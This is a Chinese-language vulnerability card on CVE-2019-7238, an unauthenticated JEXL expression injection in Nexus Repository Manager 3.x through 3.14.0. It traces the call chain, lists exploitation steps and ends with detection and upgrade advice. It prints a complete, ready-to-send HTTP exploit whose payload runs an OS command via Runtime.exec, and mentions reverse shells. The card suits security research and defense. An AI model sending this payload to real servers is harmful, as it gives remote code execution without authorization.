---
id: web-java-component-nexus-extdirect-previewassets-jexl-injection-rce
title: Nexus Repository Manager 3 未授权 previewAssets JEXL 表达式注入：extdirect filter 传 expression/type=jexl 直接 RCE（CVE-2019-7238，3.x-3.14.0）
type: scenario
domain: web
path: web/java/component
technique: nexus-extdirect-previewassets-jexl-injection-rce
tags:
- web
- java
- nexus
- jexl
- expression-injection
- rce
- unauth
- extdirect
cve:
- CVE-2019-7238
severity: critical
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
affected_versions: <= 3.14.0
verification:
  verified_by: verifier-V994
  verified_at: '2026-11-21T18:10:11+08:00'
  notes: 已对照原文及关键图（16-20、24-25）核对：nexus-web.xml DelegatingFilter、DispatcherBase dispatch 反射调度、ComponentComponent.previewAssets 取 repositoryName/expression/type 并 jexlExpressionValidator.validate、JexlSelector 构造 createExpression、SelectorManagerImpl.evaluate -> JexlSelector.evaluate expression.get().evaluate 与卡内链一致；PoC 的 coreui_Component/previewAssets/filter expression/type=jexl/233.class.forName(...Runtime).exec(touch /tmp/rai4over) 与原文逐字一致；CVE-2019-7238、影响 3.x-3.14.0、修复 3.15.0 与原文一致，affected_versions 保留；其余 18 张图为 JEXL 引擎解析/调试细节，按图片预算策略性未读；dedup 与其它 Nexus CVE 卡不同链；dup-scan 无涉及 pair；未实际复现。
url: /docs/web/java/component/web-java-component-nexus-extdirect-previewassets-jexl-injection-rce/
draft: false
kb_aliases:
- Nexus JEXL3 表达式注入
- CVE-2019-7238
- coreui_Component previewAssets
- extdirect 未授权 RCE
- JexlSelector 注入
- Nexus 3.14.0 getshell
---

## 一句话结论

Nexus Repository Manager OSS/Pro 3.x–3.14.0 的 ExtDirect 接口 `POST /service/extdirect` 对 `coreui_Component.previewAssets` 未做权限校验；攻击者未登录即可在 `data[0].filter` 中提交 `{property:"expression", value:"<JEXL>", type:"jexl"}`，表达式被 `JexlExpressionValidator.validate` → `new JexlSelector(expression)` 编译后，随仓库预览查询在 `SelectorManagerImpl.evaluate → JexlSelector.evaluate` 中执行，`233.class.forName('java.lang.Runtime').getRuntime().exec(...)` 即可执行任意命令（CVE-2019-7238，3.15.0 修复）。

## 原理

- **未授权入口**：`nexus-coreui-plugin` 的 `ComponentComponent.groovy::previewAssets` 标注了 `@DirectMethod/@Timed/@ExceptionMetered`，未加权限注解；`/service/extdirect` 走 DirectJNgine 的 `DispatcherBase` 按 JSON 里的 `action/method` 反射调度到 `ComponentComponent.previewAssets`，匿名请求可达。
- **参数可控**：`previewAssets(StoreLoadParameters)` 从 `parameters.getFilter("repositoryName"/"expression"/"type")` 取三个过滤器值；`type == JexlSelector.TYPE`（`jexl`）时调用 `jexlExpressionValidator.validate(expression)`，后者直接 `new JexlSelector(expression)`。
- **表达式被编译**：`JexlSelector` 构造函数 `threadLocalJexl.get().createExpression(CALLER_INFO, expression)` 把攻击者字符串编译成 JEXL AST 存入成员（`createExpression → Engine.parse → Script`）。
- **表达式被求值**：`browseService.previewAssets` 用 `PreviewAssetsSqlBuilder` 生成 `querySuffix="and (contentExpression(@this, :jexlExpression))"`，`countAssets/countByQuery` 执行 OQL 时触发 `SelectorManagerImpl.evaluate(selectorConfiguration, variableSource)` → `createSelector` → `selector.evaluate(variableSource)` → `JexlSelector.evaluate` 中 `expression.get().evaluate(jc)`，攻击者的表达式在服务端求值。
- **JEXL 逃逸**：JEXL3 表达式可通过字面量取 class（`233.class` 即数字字面量的 `java.lang.Integer` class 对象），再 `forName` 加载 `java.lang.Runtime` 并调用 `getRuntime().exec(...)`；文章本地与 Nexus 3.14.0 Docker 均验证 `touch /tmp/rai4over` 成功。表达式在查询过滤阶段执行，无需任何仓库写权限。
- **前置**：`repositoryName` 需为 `*` 或真实仓库名，使 `getPreviewRepositories` 返回非空；Nexus 默认存在 Maven 仓库，满足条件。

## 触发条件

- 目标为 Nexus Repository Manager OSS/Pro 3.x–3.14.0（3.15.0 修复）。
- `/service/extdirect` 可从攻击者位置访问（默认 8081），且存在至少一个仓库。
- 无需任何凭证（未授权），也无需管理员开启特殊功能。

## 利用步骤

1. 确认目标版本（登录页/`/service/rest/v1/status`、`/service/rest/v1/status/check` 等响应特征）在受影响区间。
2. 直接向 `/service/extdirect` 发送 JSON-RPC（可带 `X-Requested-With: XMLHttpRequest`，无 Cookie）。
3. `data[0].filter` 中设置 `repositoryName:*`、`type:jexl`、`expression:<JEXL 命令执行表达式>`。
4. 观察响应；命令执行无直接回显时，用写文件/反弹 shell/DNS 外带确认（文章用 `touch /tmp/rai4over`）。
5. 修复建议/授权测试后清理落地文件。

## PoC

```http
POST /service/extdirect HTTP/1.1
Host: target:8081
Content-Type: application/json
X-Requested-With: XMLHttpRequest

{
  "action": "coreui_Component",
  "method": "previewAssets",
  "data": [
    {
      "page": 1, "start": 0, "limit": 50,
      "sort": [{"property": "name", "direction": "ASC"}],
      "filter": [
        {"property": "repositoryName", "value": "*"},
        {"property": "expression", "value": "233.class.forName('java.lang.Runtime').getRuntime().exec('touch /tmp/rai4over')"},
        {"property": "type", "value": "jexl"}
      ]
    }
  ],
  "type": "rpc",
  "tid": 8
}
```

```text
验证：进入 Nexus 容器执行 ls /tmp/rai4over，文件存在即 RCE 成立。
```

## 变体与关联

- 变体：同一 extdirect/JexlSelector 链可用 `type:"csel"` 走 CSEL 表达式校验分支；也可用其它 JEXL gadget（`new java.lang.ProcessBuilder(...)`、反射调用）替代 `233.class.forName`。
- 关联：[[web-java-component-nexus-cve-2020-10199-el-injection-bcel-rce]]（3.21.1 及之前的仓库组 EL 注入，已认证）、[[web-java-component-nexus-cve-2020-10204-hibernate-validator-escaped-el-bypass]]、[[web-java-component-nexus-cve-2018-16621-roles-bean-validation-el-injection]]（同产品不同 CVE/入口）；[[web-java-expression-jexl-new-processbuilder-command-exec]]（JEXL 命令执行通用 gadget）。
- 边界：3.15.0 起 previewAssets 增加权限校验/表达式白名单；若 `/service/extdirect` 被前置代理限制仅内网可达，未授权链不可直接利用。

## 检测与防御

- 升级到 Nexus 3.15.0 或更高版本；无法升级时在反向代理/WAF 拦截 `/service/extdirect` 中 `coreui_Component.previewAssets` 且 `type` 为 `jexl` 的请求。
- 审计匿名对 `/service/extdirect` 的访问；Nexus 不应暴露在公网，管理端口限制来源 IP。
- 检测：请求体同时出现 `"action":"coreui_Component"`、`"method":"previewAssets"`、`"type":"jexl"`、`class.forName`/`getRuntime`/`ProcessBuilder`；Nexus 进程出现 `exec` 子进程或异常临时文件。
- 加固：以低权限用户运行 Nexus，限制其可写目录与出网；关闭不必要的匿名访问。
